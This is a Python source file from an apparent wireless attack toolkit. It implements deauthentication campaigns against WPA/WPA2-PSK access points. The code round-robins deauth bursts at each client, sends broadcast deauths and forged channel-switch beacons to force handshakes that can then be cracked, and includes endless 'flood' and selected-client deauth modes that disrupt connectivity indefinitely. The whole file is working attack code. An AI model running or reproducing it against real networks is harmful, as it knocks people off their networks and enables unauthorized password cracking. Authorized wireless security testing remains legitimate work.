"""Deauth campaign: provoke a WPA/WPA2-PSK re-handshake for the always-on capture.

Round-robins each associated client with a two-way deauth burst, then a broadcast
deauth, then a CSA beacon burst each round, until the passive capture records a NEW
crackable handshake (or the user stops). PMF-required targets ignore deauths: CSA only.
It needs no fake MAC and no association: a channel-only lease for TX, and the sink for
the stop condition. The always-on
capture fills ``ap.handshakes``; deauth only kicks clients into re-handshaking.
"""
from __future__ import annotations

import asyncio
import logging
from typing import Callable, Optional

from wifit3.campaigns.eviltwin.campaign import csa_target_channel
from wifit3.crack.handshake import PSK_CAPTURE_AKMS, crackable_captures
from wifit3.dot11.csa import build_csa_beacon
from wifit3.dot11.pmf import PmfPosture
from wifit3.models import AccessPoint

from . import treelog
from .campaign import Campaign

logger = logging.getLogger(__name__)

BURST_ROUNDS = 10        # deauth_client rounds per client per pass (matches the one-shot X)
BCAST_COUNT = 20         # broadcast-deauth frames at the end of each round
SETTLE_SEC = 6.0         # wait after a burst for the provoked handshake to land
CSA_COUNT = 16           # CSA beacons per burst
CSA_GAP_SEC = 0.104      # ~one beacon interval (100 TU) between CSA beacons


class DeauthCampaign(Campaign):
    """Deauth / CSA a WPA/WPA2-PSK target's clients until the capture records a new handshake."""

    button_id = "btn-deauth"
    key = "deauth"
    hotkey = ("D", "AutoDeauth")
    idle_label = "AutoDeauth"
    run_label = "Stop Deauth"
    idle_variant = "primary"
    run_variant = "error"

    activity_label = "Deauth"
    stops_on_capture = True
    sends_broadcast = True
    sends_csa = True

    @classmethod
    def visible(cls, ap: AccessPoint) -> bool:
        """WPA/WPA2-PSK only: a PSK-family AKM must be confirmed. Hides WEP/open/SAE-only/unconfirmed."""
        return bool(PSK_CAPTURE_AKMS & set(ap.akm_suites))

    @classmethod
    def ineligible_reason(cls, ap: AccessPoint) -> Optional[str]:
        if ap.pmf_posture not in (PmfPosture.REQUIRED, PmfPosture.INVALID):
            return None
        if cls.sends_csa:
            return None if ap.last_beacon_frame else "PMF required or invalid: CSA needs a captured beacon"
        return "PMF required or invalid: no CSA fallback, deauth frames are refused"

    def status_under_card(self) -> str:
        return f"● {self.activity_label}"

    def status_headlines(self, vault) -> list[str]:
        return [f"[bold cyan]● {self.activity_label}[/bold cyan] forcing a re-handshake",
                f"[dim]client acks:{self.client_acks}/{self.client_sent} · "
                f"bcast:{self.bcast_sent} · csa:{self.csa_sent}[/dim]"]

    def __init__(self, array, target, log=None):
        super().__init__(ap=target, array=array)
        self.target = target
        self.log = log or (lambda _m: None)
        self.client_acks = 0
        self.client_sent = 0
        self.bcast_sent = 0
        self.csa_sent = 0
        self.captured = False
        self._captures_before_start: set[tuple[str, bytes]] = set()

    def _crackable_captures(self) -> set[tuple[str, bytes]]:
        ap = self.array.access_points.get(self.target.bssid.lower())
        if ap is None:
            return set()
        return crackable_captures(ap)

    def _new_capture(self) -> bool:
        """A crackable capture landed since we started; one held before the start doesn't count."""
        return bool(self._crackable_captures() - self._captures_before_start)

    def _target_clients(self) -> list[str]:
        target = self.target.bssid.lower()
        own = self.array.forged_macs
        return [mac for mac, c in self.array.clients.items()
                if (c.bssid or "").lower() == target and mac not in own]

    def _should_end(self) -> bool:
        return self.stopped or (self.stops_on_capture and self._new_capture())

    def _csa_frame(self) -> Optional[bytes]:
        beacon = self.target.last_beacon_frame
        if not beacon:
            return None
        channel = self.target.channel
        return build_csa_beacon(beacon, csa_target_channel(channel), from_channel=channel)

    async def _send_csa_burst(self, iface, frame: bytes) -> None:
        for _ in range(CSA_COUNT):
            if self.stopped:
                return
            await iface.send_no_wait(frame)
            self.csa_sent += 1
            await asyncio.sleep(CSA_GAP_SEC)

    async def _settle(self) -> None:
        await self.array.wait_until(self._should_end, SETTLE_SEC)

    async def _loop(self) -> None:
        self._captures_before_start = self._crackable_captures()
        deauth_allowed = self.target.pmf_posture in (PmfPosture.DISABLED, PmfPosture.OPTIONAL)
        csa = self._csa_frame() if self.sends_csa else None
        if not deauth_allowed and csa is None:
            self.log(treelog.leaf("PMF required or invalid and no beacon captured: nothing to send"))
            return
        if not deauth_allowed:
            self.log(treelog.leaf("PMF required or invalid: CSA only"))
        else:
            targets = f"targeting {len(self._target_clients())} client(s)"
            self.log(treelog.leaf(targets + (" + broadcast" if self.sends_broadcast else "")))
        async with self.array.lease(channel=self.target.channel, iface=self.iface) as iface:
            while not self._should_end():
                if deauth_allowed:
                    for mac in self._target_clients():
                        if self._should_end():
                            break
                        self.log(f"Deauthing client [cyan]{mac}[/cyan]…")
                        res = await iface.deauth_client(self.target.bssid, mac, rounds=BURST_ROUNDS)
                        self.client_sent += res.total_sent
                        self.client_acks += res.total_acked
                        await self._settle()
                    if self._should_end():
                        break
                    if self.sends_broadcast:
                        self.log("Deauthing [cyan]broadcast[/cyan]…")
                        self.bcast_sent += await iface.deauth_broadcast(self.target.bssid,
                                                                        count=BCAST_COUNT)
                        await self._settle()
                if self._should_end() or csa is None:
                    continue
                self.log("Sending [cyan]CSA[/cyan] beacons…")
                await self._send_csa_burst(iface, csa)
                await self._settle()
        self.captured = self._new_capture()


class DeauthFloodCampaign(DeauthCampaign):
    """The same round-robin + broadcast passes, endlessly: only a user stop ends it, so a
    capture landing does not free the radio."""

    button_id = "btn-deauth-flood"
    key = "deauth_flood"
    hotkey = None
    idle_label = "Deauth Flood"
    run_label = "Stop Flood"
    activity_label = "Deauth Flood"
    stops_on_capture = False
    sends_csa = False


class SelectedClientDeauthCampaign(DeauthCampaign):
    """Endless deauth of the picked clients only: no broadcast, no CSA, no capture-stop."""

    button_id = "btn-deauth-selected"
    key = "deauth_selected"
    hotkey = None
    idle_label = "Selected Deauth"
    run_label = "Stop Selected"
    activity_label = "Selected Deauth"
    stops_on_capture = False
    sends_broadcast = False
    sends_csa = False

    def __init__(self, array, target, selected_macs: Callable[[], list[str]], log=None):
        super().__init__(array, target, log=log)
        self._selected_macs = selected_macs

    def _target_clients(self) -> list[str]:
        picked = set(self._selected_macs())
        return [mac for mac in super()._target_clients() if mac in picked]
